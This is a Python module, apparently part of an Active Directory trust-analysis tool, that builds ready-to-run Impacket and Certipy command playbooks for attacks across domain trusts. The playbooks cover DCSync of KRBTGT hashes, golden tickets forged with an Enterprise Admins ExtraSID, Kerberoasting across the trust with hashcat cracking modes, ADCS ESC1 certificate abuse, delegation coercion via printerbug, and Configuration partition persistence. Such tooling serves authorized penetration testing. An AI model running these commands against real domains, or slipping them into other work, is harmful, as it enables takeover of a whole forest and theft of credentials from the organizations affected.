"""Impacket suite command templates for Linux toolset."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def extrasids_golden(trust: Trust) -> list[dict]:
    """ExtraSIDs golden ticket commands using Impacket."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-DOMAIN-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync the KRBTGT hash from {source}",
            "prereq": f"Domain Admin access on {source}",
            "command": (
                f"secretsdump.py '{source}/ADMIN:PASSWORD@{source.split('.')[0]}-dc.{source}'"
                f" -just-dc-user '{trust.target_netbios or source.split('.')[0]}\\krbtgt'"
            ),
            "notes": [
                "Replace ADMIN:PASSWORD with your DA credentials.",
                "You can also use -hashes :NTHASH for pass-the-hash.",
            ],
        },
        {
            "step": 2,
            "title": "Forge golden ticket with ExtraSIDs",
            "prereq": "KRBTGT NTLM hash from step 1",
            "command": (
                f"ticketer.py -nthash <KRBTGT_HASH> -domain-sid <{source.upper()}-SID>"
                f" -domain {source}"
                f" -extra-sid {target_sid}-519"
                f" Administrator"
            ),
            "notes": [
                f"The -extra-sid value is the Enterprise Admins SID of {target}: {target_sid}-519",
                "If AES is required: use -aesKey <AES256_KEY> instead of -nthash.",
            ],
        },
        {
            "step": 3,
            "title": "Use the forged ticket",
            "prereq": "Golden ticket from step 2",
            "command": (
                "export KRB5CCNAME=Administrator.ccache\n"
                f"psexec.py -k -no-pass {source}/Administrator@{target.split('.')[0]}-dc.{target}"
            ),
            "notes": [
                "Ensure your /etc/krb5.conf has the target domain's KDC configured.",
                "You may need to add the DC hostname to /etc/hosts.",
            ],
        },
    ]


def sid_history(trust: Trust) -> list[dict]:
    """SID history injection commands using Impacket."""
    source = trust.source_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync KRBTGT from {source}",
            "prereq": f"Domain Admin on {source}",
            "command": (
                f"secretsdump.py '{source}/ADMIN:PASSWORD@DC-IP'"
                f" -just-dc-user 'krbtgt'"
            ),
        },
        {
            "step": 2,
            "title": "Forge ticket with SID history",
            "command": (
                f"ticketer.py -nthash <KRBTGT_HASH> -domain-sid <{source.upper()}-SID>"
                f" -domain {source}"
                f" -extra-sid {target_sid}-519"
                f" Administrator"
            ),
            "notes": [
                "Functionally similar to ExtraSIDs golden ticket.",
            ],
        },
    ]


def foreign_membership(trust: Trust) -> list[dict]:
    """Foreign group membership enumeration commands."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate foreign group memberships in {target}",
            "command": (
                f"# Using ldapsearch via ldap3 or manual LDAP query:\n"
                f"# Base: CN=ForeignSecurityPrincipals,DC={',DC='.join(target.split('.'))}\n"
                f"# Filter: (objectClass=foreignSecurityPrincipal)\n"
                f"# Then resolve group membership for each principal\n"
                f"\n"
                f"# Or use pywerview:\n"
                f"pywerview get-foreigngroupmember -t {target} --dc-ip DC-IP"
            ),
        },
    ]


def cross_kerberoast(trust: Trust) -> list[dict]:
    """Cross-trust Kerberoasting commands."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Kerberoast across trust to {target}",
            "command": (
                f"GetUserSPNs.py -target-domain {target}"
                f" '{source}/USER:PASSWORD' -dc-ip <TARGET-DC-IP>"
                f" -request"
            ),
            "notes": [
                f"Uses credentials from {source} to request TGS for SPNs in {target}.",
                "The trust relationship provides the inter-realm referral.",
                "Crack the output with hashcat -m 13100 (RC4) or -m 19700 (AES).",
            ],
        },
    ]


def cross_adcs(trust: Trust) -> list[dict]:
    """Cross-trust ADCS abuse commands."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate vulnerable cert templates in {target}",
            "command": (
                f"certipy find -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP> -vulnerable"
            ),
            "notes": [
                "Look for templates that allow enrollment from foreign principals.",
                "ESC1: Client auth + enrollee supplies subject + foreign enrollment.",
            ],
        },
        {
            "step": 2,
            "title": "Request certificate from vulnerable template",
            "prereq": "Vulnerable template identified in step 1",
            "command": (
                f"certipy req -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP>"
                f" -ca <CA-NAME> -template <TEMPLATE-NAME>"
                f" -upn administrator@{target}"
            ),
        },
        {
            "step": 3,
            "title": "Authenticate with the certificate",
            "prereq": "Certificate from step 2",
            "command": (
                f"certipy auth -pfx administrator.pfx -dc-ip <TARGET-DC-IP>"
            ),
        },
    ]


def tgt_delegation(trust: Trust) -> list[dict]:
    """TGT delegation / unconstrained delegation abuse."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find unconstrained delegation servers in {target}",
            "command": (
                f"findDelegation.py '{target}/USER:PASSWORD'"
                f" -dc-ip <TARGET-DC-IP> -target-domain {target}"
            ),
            "notes": [
                "Look for servers with TRUSTED_FOR_DELEGATION flag.",
            ],
        },
        {
            "step": 2,
            "title": "Coerce authentication to capture TGT",
            "prereq": "Control of an unconstrained delegation server",
            "command": (
                f"# Start listener on the unconstrained delegation server\n"
                f"krbrelayx.py -aesKey <SERVER_AES_KEY>\n"
                f"\n"
                f"# Coerce authentication from a DC:\n"
                f"printerbug.py '{target}/USER:PASSWORD'@<TARGET-DC>"
                f" <UNCONSTRAINED-SERVER>"
            ),
        },
    ]


def config_partition(trust: Trust) -> list[dict]:
    """Configuration partition abuse commands."""
    source = trust.source_domain.lower()

    return [
        {
            "step": 1,
            "title": "Enumerate Configuration partition access",
            "command": (
                f"# DA of any domain in the forest can modify Configuration:\n"
                f"secretsdump.py '{source}/ADMIN:PASSWORD@FOREST-ROOT-DC'"
                f" -just-dc-ntlm"
            ),
            "notes": [
                "Configuration partition is forest-wide.",
                "Can add new certificate templates, modify sites/services.",
                "Consider ADCS persistence via new templates.",
            ],
        },
    ]


def shadow_principals(trust: Trust) -> list[dict]:
    """PAM trust shadow principal enumeration."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": "Enumerate shadow principals",
            "command": (
                f"# LDAP query to Configuration partition:\n"
                f"# Base: CN=Shadow Principal Configuration,CN=Services,"
                f"CN=Configuration,DC={',DC='.join(target.split('.'))}\n"
                f"# Filter: (objectClass=msDS-ShadowPrincipal)\n"
                f"# Attributes: msDS-ShadowPrincipalSid, member"
            ),
            "notes": [
                "Shadow principals map bastion forest users to production forest groups.",
                "msDS-ShadowPrincipalSid shows which group is being shadowed.",
            ],
        },
    ]


# Registry of all command generators
IMPACKET_COMMANDS = {
    "extrasids_golden": extrasids_golden,
    "sid_history": sid_history,
    "foreign_membership": foreign_membership,
    "cross_kerberoast": cross_kerberoast,
    "cross_adcs": cross_adcs,
    "tgt_delegation": tgt_delegation,
    "config_partition": config_partition,
    "shadow_principals": shadow_principals,
}
